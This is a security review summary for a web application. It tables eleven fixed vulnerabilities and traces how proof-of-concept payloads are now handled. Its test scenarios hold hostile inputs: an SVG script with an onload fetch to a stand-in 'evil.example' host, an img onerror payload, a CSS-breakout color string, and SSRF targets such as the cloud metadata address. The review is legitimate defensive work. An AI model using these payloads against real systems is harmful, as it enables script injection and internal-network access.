# Security Summary

**Reviewed Files**: 51
**Issues Resolved**: 11

### Issues Resolved
| Area | File | Line | What Was Happening | Impact | Status | How It Was Fixed |
|---|---|---|---|---|---|---|
| Unsanitized SVG HTML Rendering | `src/components/studios/ImageStudio.tsx` | 321 | Generated SVG strings were injected directly into the DOM via raw HTML rendering, allowing active markup or event attributes to execute in the browser. | High | Fixed | Removed raw HTML injection, added `sanitizeSvgMarkup` (`src/lib/sanitize.ts` & `server/studios.ts`), and rendered previews inside a sandboxed `<img>` data URI (`svgToSafeDataUrl`). |
| Unsanitized SVG Design Rendering | `src/components/studios/DesignStudio.tsx` | 200 | AI-generated SVG design previews were inserted with `dangerouslySetInnerHTML` and exported without stripping executable tags or handlers. | High | Fixed | Replaced raw HTML injection with `svgToSafeDataUrl`, sanitized SVGs server-side and client-side prior to export or preview, and blocked unsafe CSS/script directives. |
| Embeddable Widget Shadow DOM Injection | `server/widgetBuilder.ts` | 40 | Widget colors, title, and welcome messages were interpolated directly into `shadow.innerHTML`, permitting CSS breakouts or HTML injection on host websites. | High | Fixed | Added `safeHex` validation on `primaryColor` and `accentColor` (enforced server-side via `isValidHexColor` in `server.ts`) and assigned `#w-title` and `#w-welcome` exclusively via `.textContent`. |
| Unvalidated External Citation URLs | `src/components/studios/ResearchStudio.tsx` | 147 | Research source links rendered external `uri` values directly in `<a href>` without restricting protocols to `http:` or `https:`. | Medium | Fixed | Added `toSafeExternalHref` (`src/lib/sanitize.ts:39`) to allow only valid `http:`/`https:` URLs and omit unsafe or malformed links. |
| Server-Side Request Forgery (SSRF) DNS & IPv4/IPv6 Bypasses | `server/security.ts` | 370 | Outbound URL validation only inspected raw hostnames synchronously, leaving DNS rebinding to internal IPs, embedded credentials, `0.0.0.0`, and IPv4-mapped IPv6 addresses open on webhooks and automations. | High | Fixed | Hardened `validateSafeExternalUrl` against credentialed URLs and non-canonical IPs, and enforced async DNS resolution checks (`assertPublicUrlResolvesSafely`) on automation and webhook registration/execution (`server.ts:3230, 3331, 3434`). |
| Unthrottled Email Verification & Admin Claim Endpoints | `server.ts` | 405 | `/api/auth/verify-email` and `/api/auth/claim-admin` lacked dedicated per-IP rate limiting and used standard string comparison on verification codes and passcodes. | High | Fixed | Added per-IP request throttling (`checkRateLimit`) on both routes and switched secret/code comparison to SHA-256 constant-time matching (`constantTimeEqual` in `server/security.ts:39`). |
| Unthrottled Public Support Form | `server.ts` | 4378 | `/api/support` accepted unlimited public submissions without rate limits, email format verification, or prohibited-content filtering. | Medium | Fixed | Added per-IP rate limiting, email syntax validation, length clamping, and `checkProhibitedContent` moderation on public support tickets. |
| Unbounded Rate-Limiter & Expired Session Retention | `server/security.ts` | 148 | In-memory rate-limit buckets could grow indefinitely under distributed traffic, and expired database sessions were only pruned on explicit user reads. | Medium | Fixed | Bounded `rateBuckets` (`MAX_RATE_BUCKETS = 10000`) with expired-entry pruning and oldest-key eviction, and added `purgeExpiredSessions` (`server/db.ts:45`) on startup and an hourly background interval (`server.ts:180`). |
| CSV Formula Injection & Header Filename Injection | `server.ts` | 1843 | Accounting CSV exports wrote raw values directly to cells, and receipt/shared-vault download headers interpolated unsanitized filenames without sandbox headers. | Medium | Fixed | Added RFC-4180 + formula-prefix escaping (`escapeCsvCell`), filename header sanitization (`sanitizeHeaderFilename`), and `Content-Security-Policy: sandbox; default-src 'none'` on shared vault downloads (`server.ts:1447`). |
| Unhandled JSON Parse Errors & Verbose Error Leakage | `server.ts` | 4412 | Raw `JSON.parse` calls across server/client components could crash handlers on malformed persisted JSON, and routes returned raw internal error messages or Express HTML error pages. | Medium | Fixed | Replaced unsafe JSON parsing with `safeJsonParse` across server and client modules, mapped internal exceptions through `toPublicErrorMessage`, disabled `x-powered-by`, and added a global JSON `/api` error shield (`server.ts:4412`) plus React `<ErrorBoundary>` (`src/main.tsx:7`). |
| Shared-Browser Offline Cache & Unvalidated Local Storage | `src/App.tsx` | 101 | Logging out cleared the in-memory session token but left offline cached conversations in `localStorage`, and `loadOfflineConversations` trusted parsed storage objects without shape checks. | Low | Fixed | Cleared offline cached conversations on logout (`saveOfflineConversations([])`) and validated array/message structure on `loadOfflineConversations` (`src/lib/safeFetch.ts:176`). |

### Safeguards Verified
| Area | File | How It's Protected |
|---|---|---|
| API Keys & Secrets | `.env.example`, `server.ts`, `server/modelHub.ts` | Gemini and provider API keys live solely in server-side `process.env` and never enter Vite client bundles (`VITE_` holds no secrets); admin bootstrap uses `ADMIN_PASSCODE` or a one-time atomic hashed claim. |
| Database Queries | `server/db.ts`, `server.ts` | All SQLite operations via `sql.js` use parameterized `?` bindings (`runSql`, `queryAll`, `queryOne`) with zero raw user string concatenation. |
| Passwords, Tokens & Encryption | `server/security.ts` | Passwords use per-user salted `scrypt` (`64` bytes + `timingSafeEqual`); session tokens and API keys are stored as SHA-256 digests; sensitive secrets (MFA TOTP, webhook secrets, provider keys) are encrypted at rest with AES-256-GCM. |
| Authentication & Ownership Checks | `server.ts` | Protected routes enforce `requireAuth`, `requireAdmin`, or `requireApiKey`, verify resource `user_id` ownership, and scope widget access to allowed `Origin` headers with `Vary: Origin`. |
| Transitive Build Dependencies | `package.json`, `bun.lock` | `bun audit` ran clean for all runtime packages (`express`, `@google/genai`, `sql.js`, `react`, `three`), reporting only 4 moderate build-time advisories inside `vite-plugin-pwa > workbox-build` (`glob` / `minimatch`), unreachable at runtime. |

## PoC Verification

### 1. Stored/Reflected SVG Script Execution in Studios
#### Summary
| Field | Value |
|---|---|
| Issue Type | Unsanitized SVG Rendering |
| Impact | High |
| Affected File | `src/components/studios/ImageStudio.tsx:321`, `src/components/studios/DesignStudio.tsx:200`, `server/studios.ts` |
| Test Scenario | `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect onload="fetch('https://evil.example')" width="100" height="100"/></svg>` |

#### How It Was Fixed
Removed raw HTML DOM insertion (`dangerouslySetInnerHTML`), stripped executable tags (`<script>`, `<foreignObject>`, `<iframe>`), event attributes (`on*`), and `javascript:`/`vbscript:` URIs via `sanitizeSvgMarkup`, and rendered previews inside an isolated `<img src={svgToSafeDataUrl(...)} />`.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Model or saved artifact returns SVG markup to `server/studios.ts` | Passes through `sanitizeSvgMarkup` before storage/response |
| 2 | Client studio receives `svgMarkup` / `svgPreview` and prepares preview | `svgToSafeDataUrl` (`src/lib/sanitize.ts:24`) strips `<script>` and `onload=` before base64 encoding |
| 3 | Component renders `<img src={safeSvgUrl} />` instead of DOM nodes | **Handled Safely** (browser renders image without script execution context) |

---

### 2. Embeddable Widget Shadow DOM Injection
#### Summary
| Field | Value |
|---|---|
| Issue Type | Cross-Site HTML/CSS Injection in Widget Script |
| Impact | High |
| Affected File | `server/widgetBuilder.ts:40`, `server.ts:2522, 2710` |
| Test Scenario | `name: "<img src=x onerror=alert(1)>"`, `primaryColor: "#F2B705;}</style><script>alert(1)</script>"` |

#### How It Was Fixed
Color fields are validated against strict 3- or 6-digit hex patterns (`isValidHexColor` on backend and `safeHex` in `widget.js`), and widget display strings (`name`, `welcomeMessage`, chat messages) are assigned via `.textContent` instead of HTML concatenation.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Malicious color or title saved or served via `/api/widgets` or `/api/widget/config` | `isValidHexColor` (`server.ts:2522, 2710`) falls back to `#F2B705` |
| 2 | Host page runs `/widget.js`, which passes colors through `safeHex` (`server/widgetBuilder.ts:35`) | CSS rule injection blocked |
| 3 | Lines `71-72` set `titleEl.textContent` and `welcomeEl.textContent` | **Handled Safely** (`<img ...>` renders strictly as literal text) |

---

### 3. Webhook & Automation SSRF via DNS Resolution or Non-Canonical IPs
#### Summary
| Field | Value |
|---|---|
| Issue Type | Server-Side Request Forgery (SSRF) |
| Impact | High |
| Affected File | `server/security.ts:370`, `server.ts:3230, 3331, 3434` |
| Test Scenario | `http://169.254.169.254/latest/meta-data/`, `http://0.0.0.0:3000/api/admin/overview`, or a hostname resolving via DNS `A`/`AAAA` to `10.0.0.5` |

#### How It Was Fixed
Outbound URL checks parse the URL, forbid embedded credentials, reject loopback/private/link-local/unspecified/hex/octal IPs and IPv4-mapped IPv6 addresses, and perform `dns.lookup(..., { all: true })` in `assertPublicUrlResolvesSafely` before storing or dispatching requests.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Request reaches `POST /api/automations`, `POST /api/automations/:id/run`, or `POST /api/console/webhooks` | Calls `await assertPublicUrlResolvesSafely(url)` |
| 2 | `validateSafeExternalUrl` rejects `169.254.169.254` and `0.0.0.0`; DNS lookup rejects any resolved internal IP | Returns `{ safe: false }` before `fetch()` is ever invoked |
| 3 | Server responds HTTP `400` without making outbound network traffic | **Handled Safely** |

---

### 4. Malformed JSON Payload, Error Disclosure & Auth Verification Throttling
#### Summary
| Field | Value |
|---|---|
| Issue Type | Missing Rate Limit / Timing Comparison / Raw Error Disclosure |
| Impact | Medium-High |
| Affected File | `server.ts:166, 405, 505, 4412`, `server/security.ts:39, 148, 283` |
| Test Scenario | Burst of 15 `POST /api/auth/verify-email` attempts, plus `POST /api/auth/login` with malformed JSON `{bad` |

#### How It Was Fixed
Added per-IP bounded rate limiting (`checkRateLimit`), SHA-256 `constantTimeEqual` code verification, disabled `x-powered-by`, sanitized exception messages via `toPublicErrorMessage`, and added a global 4-argument Express `/api` error handler returning structured JSON `400`/`500`.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Repeated `POST /api/auth/verify-email` hits `checkRateLimit` (`server.ts:406`) | Requests past 12/15 min receive HTTP `429` |
| 2 | Valid-rate attempt compares codes with `constantTimeEqual` (`server.ts:431`) | Constant-time SHA-256 comparison prevents timing leaks |
| 3 | Malformed `{bad` JSON triggers `entity.parse.failed` caught at `server.ts:4412` | **Handled Safely** (returns clean JSON `400` with no stack trace or `X-Powered-By`) |
